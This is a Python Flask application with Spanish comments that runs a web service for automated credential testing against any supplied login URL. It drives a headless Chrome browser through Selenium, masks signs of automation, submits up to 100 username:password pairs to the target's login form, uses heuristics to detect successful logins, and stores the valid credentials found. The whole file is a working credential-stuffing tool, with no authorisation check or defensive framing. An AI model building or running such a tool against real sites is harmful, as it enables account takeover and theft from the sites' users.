from flask import Flask, request, jsonify, send_from_directory
from flask_cors import CORS
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from selenium.common.exceptions import TimeoutException, WebDriverException
import time
import random
import os
import shutil
from datetime import datetime, timedelta
import threading
from urllib.parse import urlparse, parse_qs
from queue import Queue, Empty
from contextlib import contextmanager
import json

app = Flask(__name__, static_folder='.')
CORS(app)

# ============= CONFIGURACIÓN OPTIMIZADA =============
# Pool de navegadores reutilizables (evita crear/destruir constantemente)
BROWSER_POOL_SIZE = 5
browser_pool = Queue(maxsize=BROWSER_POOL_SIZE)
pool_lock = threading.Lock()

# Sesiones por usuario (en memoria)
sessions = {}
sessions_lock = threading.Lock()

# ============= POOL DE NAVEGADORES =============
def create_driver():
    """Crea navegador optimizado"""
    options = Options()
    options.add_argument('--headless=new')
    options.add_argument('--no-sandbox')
    options.add_argument('--disable-dev-shm-usage')
    options.add_argument('--disable-gpu')
    options.add_argument('--window-size=1366,768')
    options.add_argument('--disable-blink-features=AutomationControlled')
    options.add_argument('--user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
    options.add_argument('--disable-extensions')
    options.add_argument('--disable-images')  # NO cargar imágenes = 50% más rápido
    
    prefs = {"profile.managed_default_content_settings.images": 2}
    options.add_experimental_option("prefs", prefs)
    options.add_experimental_option("excludeSwitches", ["enable-automation"])
    
    service = Service(executable_path=shutil.which('chromedriver') or '/usr/local/bin/chromedriver')
    driver = webdriver.Chrome(service=service, options=options)
    driver.set_page_load_timeout(30)
    driver.implicitly_wait(5)
    
    return driver

def initialize_browser_pool():
    """Inicializa pool de navegadores"""
    for _ in range(BROWSER_POOL_SIZE):
        try:
            driver = create_driver()
            browser_pool.put(driver)
        except Exception as e:
            print(f"Error creando driver: {e}")

@contextmanager
def get_browser():
    """Context manager para obtener/devolver navegador del pool"""
    driver = None
    try:
        driver = browser_pool.get(timeout=60)
        yield driver
    except Empty:
        # Si pool vacío, crear temporal
        driver = create_driver()
        yield driver
    finally:
        if driver:
            try:
                driver.delete_all_cookies()
                try:
                    browser_pool.put_nowait(driver)
                except:
                    driver.quit()
            except:
                try:
                    driver.quit()
                except:
                    pass

# Inicializar pool al arrancar
initialize_browser_pool()

# ============= GESTIÓN DE SESIONES =============
def get_session(session_id):
    """Obtiene sesión de usuario"""
    with sessions_lock:
        if session_id not in sessions:
            sessions[session_id] = {
                'running': False,
                'progress': 0,
                'total': 0,
                'current': '',
                'logs': [],
                'results': {'success': 0, 'failed': 0, 'valid_credentials': []},
                'last_heartbeat': datetime.now()
            }
        return sessions[session_id]

def add_log(session_id, message, log_type='info'):
    """Agrega log a sesión"""
    session = get_session(session_id)
    timestamp = datetime.now().strftime("%H:%M:%S")
    session['logs'].append({'time': timestamp, 'message': message, 'type': log_type})
    
    if len(session['logs']) > 100:
        session['logs'].pop(0)
    
    print(f"[{session_id[:8]}] [{log_type.upper()}] {message}")

def is_client_alive(session_id, timeout_seconds=30):
    """Verifica si cliente sigue conectado"""
    session = get_session(session_id)
    return (datetime.now() - session['last_heartbeat']).total_seconds() < timeout_seconds

# ============= SELENIUM TESTER OPTIMIZADO =============
class SeleniumTester:
    def __init__(self, driver, target_url, session_id):
        self.driver = driver
        self.target_url = target_url
        self.session_id = session_id
        self.initial_url = None
    
    def add_log(self, message, log_type='info'):
        add_log(self.session_id, message, log_type)
    
    def wait_for_page_load(self, timeout=20):
        """Espera carga - OPTIMIZADA"""
        try:
            WebDriverWait(self.driver, timeout).until(
                lambda d: d.execute_script("return document.readyState") == "complete"
            )
            time.sleep(1.5)
            return True
        except TimeoutException:
            self.add_log("Timeout carga", "error")
            return False
    
    def find_login_fields(self):
        """Búsqueda RÁPIDA de campos"""
        if not self.wait_for_page_load():
            return None, None
        
        try:
            # PASSWORD primero
            password_field = self.driver.find_element(By.CSS_SELECTOR, "input[type='password']")
            if not password_field.is_displayed():
                return None, None
            
            # USERNAME
            username_field = None
            selectors = ["input[type='email']", "input[type='text']"]
            
            for sel in selectors:
                elements = self.driver.find_elements(By.CSS_SELECTOR, sel)
                for elem in elements:
                    if elem.is_displayed() and elem != password_field:
                        username_field = elem
                        break
                if username_field:
                    break
            
            if username_field:
                self.add_log("✓ Campos encontrados", "success")
                return username_field, password_field
            
            self.add_log("✗ Username no encontrado", "error")
            return None, None
            
        except Exception as e:
            self.add_log(f"Error buscando campos: {str(e)[:80]}", "error")
            return None, None
    
    def fill_and_submit(self, username_field, password_field, username, password):
        """Llena campos SIN delays artificiales"""
        try:
            username_field.clear()
            username_field.send_keys(username)
            
            password_field.clear()
            password_field.send_keys(password)
            
            time.sleep(0.5)
            
            # Submit
            try:
                button = self.driver.find_element(By.XPATH, "//button[@type='submit']")
                button.click()
            except:
                password_field.send_keys("\n")
            
            return True
        except Exception as e:
            self.add_log(f"Error llenando: {str(e)[:80]}", "error")
            return False
    
    def check_success(self):
        """Verificación RÁPIDA"""
        time.sleep(5)
        
        try:
            current_url = self.driver.current_url
            page_source = self.driver.page_source.lower()
            
            # Errores explícitos
            error_kw = ["incorrect", "invalid", "wrong", "failed", "error"]
            if any(kw in page_source for kw in error_kw):
                return False
            
            # Formulario login visible = fallo
            try:
                pwd_fields = self.driver.find_elements(By.CSS_SELECTOR, "input[type='password']")
                if any(p.is_displayed() for p in pwd_fields):
                    return False
            except:
                pass
            
            # Cambio de URL
            if self.initial_url:
                initial_path = urlparse(self.initial_url).path
                current_path = urlparse(current_url).path
                
                if current_path != initial_path and 'login' not in current_path.lower():
                    return True
            
            # Keywords de éxito
            success_kw = ["dashboard", "welcome", "logout", "profile", "home"]
            score = sum(1 for kw in success_kw if kw in page_source)
            
            return score >= 2
            
        except Exception as e:
            self.add_log(f"Error verificando: {str(e)[:80]}", "error")
            return False
    
    def test_credential(self, username, password):
        """Test SIN reintentos (más rápido)"""
        try:
            self.add_log(f"→ {username}", "info")
            
            self.driver.get(self.target_url)
            time.sleep(2)
            
            self.initial_url = self.driver.current_url
            
            user_field, pass_field = self.find_login_fields()
            if not user_field or not pass_field:
                return False
            
            if not self.fill_and_submit(user_field, pass_field, username, password):
                return False
            
            result = self.check_success()
            
            if result:
                self.add_log(f"🎯 VÁLIDA: {username}", "success")
            
            return result
            
        except Exception as e:
            self.add_log(f"Error: {str(e)[:80]}", "error")
            return False

# ============= THREAD DE TESTING =============
def run_test_thread(session_id, target_url, credentials):
    """Thread de testing optimizado"""
    session = get_session(session_id)
    session['running'] = True
    session['progress'] = 0
    session['total'] = len(credentials)
    session['logs'] = []
    session['results'] = {'success': 0, 'failed': 0, 'valid_credentials': []}
    
    add_log(session_id, "🚀 Iniciando test...", "info")
    
    try:
        with get_browser() as driver:
            tester = SeleniumTester(driver, target_url, session_id)
            
            for i, (username, password) in enumerate(credentials):
                # Cliente desconectado?
                if not is_client_alive(session_id):
                    add_log(session_id, "⚠ Cliente desconectado", "info")
                    break
                
                # Detenido?
                if not session['running']:
                    add_log(session_id, "⚠ Test detenido", "info")
                    break
                
                # Actualizar progreso
                session['progress'] = i + 1
                session['current'] = f"{username}:****"
                
                # Testear
                if tester.test_credential(username, password):
                    session['results']['success'] += 1
                    session['results']['valid_credentials'].append({
                        'username': username,
                        'password': password
                    })
                    time.sleep(3)
                else:
                    session['results']['failed'] += 1
                    time.sleep(random.uniform(1, 2))
    
    except Exception as e:
        add_log(session_id, f"❌ Error: {str(e)[:150]}", "error")
    
    finally:
        session['running'] = False
        add_log(session_id, "✓ Test finalizado", "info")

# ============= API ENDPOINTS =============
@app.route('/')
def index():
    return send_from_directory('.', 'index.html')

@app.route('/api/start', methods=['POST'])
def start_test():
    data = request.json
    session_id = data.get('session_id')
    target_url = data.get('target_url')
    credentials_text = data.get('credentials', '')
    
    if not session_id or not target_url:
        return jsonify({'error': 'Faltan parámetros'}), 400
    
    session = get_session(session_id)
    if session['running']:
        return jsonify({'error': 'Test ya corriendo'}), 400
    
    # Parsear credenciales
    credentials = []
    for line in credentials_text.strip().split('\n'):
        if ':' in line and not line.startswith('#'):
            parts = line.split(':', 1)
            if len(parts) == 2:
                credentials.append((parts[0].strip(), parts[1].strip()))
    
    if not credentials:
        return jsonify({'error': 'No hay credenciales válidas'}), 400
    
    if len(credentials) > 100:
        return jsonify({'error': 'Máximo 100 credenciales'}), 400
    
    # Iniciar thread
    thread = threading.Thread(target=run_test_thread, args=(session_id, target_url, credentials))
    thread.daemon = False
    thread.start()
    
    return jsonify({'message': 'Test iniciado', 'total': len(credentials)})

@app.route('/api/stop', methods=['POST'])
def stop_test():
    data = request.json
    session_id = data.get('session_id')
    
    if session_id:
        session = get_session(session_id)
        session['running'] = False
    
    return jsonify({'message': 'Test detenido'})

@app.route('/api/status', methods=['GET'])
def get_status():
    session_id = request.args.get('session_id')
    
    if not session_id:
        return jsonify({'error': 'session_id requerido'}), 400
    
    session = get_session(session_id)
    session['last_heartbeat'] = datetime.now()
    
    return jsonify(session)

@app.route('/api/clear', methods=['POST'])
def clear_logs():
    data = request.json
    session_id = data.get('session_id')
    
    if session_id:
        session = get_session(session_id)
        session['logs'] = []
        session['results'] = {'success': 0, 'failed': 0, 'valid_credentials': []}
    
    return jsonify({'message': 'Logs limpiados'})

# Cleanup al cerrar
import atexit
def cleanup_browsers():
    """Cierra todos los navegadores al terminar"""
    while not browser_pool.empty():
        try:
            driver = browser_pool.get_nowait()
            driver.quit()
        except:
            pass

atexit.register(cleanup_browsers)

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    app.run(host='0.0.0.0', port=port, debug=False, threaded=True)